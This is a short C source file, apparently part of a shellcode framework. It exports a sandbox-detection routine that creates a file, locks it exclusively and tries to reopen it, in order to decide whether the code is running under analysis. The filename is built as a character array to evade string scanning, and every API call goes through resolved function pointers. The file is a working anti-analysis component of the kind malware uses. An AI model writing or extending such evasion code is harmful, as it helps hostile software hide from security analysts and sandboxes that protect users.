#include "shellcode.h"
#include "Common.h"
SC_EXPORT BOOL export_CheckFile(PSCENV env) {
	char filename[] = {'u','s','e','r','3','3','.','d','i','l',0 };
	//const CHAR* filename = "lock_test.tmp";
	HANDLE hFile = env->m_pfnCreateFileA(filename, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
	if (hFile == INVALID_HANDLE_VALUE) return TRUE;

	OVERLAPPED ov = { 0 };
	BOOL isSandbox = !env->m_pfnLockFileEx(hFile, LOCKFILE_EXCLUSIVE_LOCK, 0, MAXDWORD, MAXDWORD, &ov)
		|| env->m_pfnCreateFileA(filename, GENERIC_READ, 0, NULL, OPEN_EXISTING, 0, NULL) != INVALID_HANDLE_VALUE;

	env->m_pfnUnlockFileEx(hFile, 0, MAXDWORD, MAXDWORD, &ov);
	env->m_pfnCloseHandle(hFile);
	env->m_pfnDeleteFileA(filename);
	return isSandbox;
}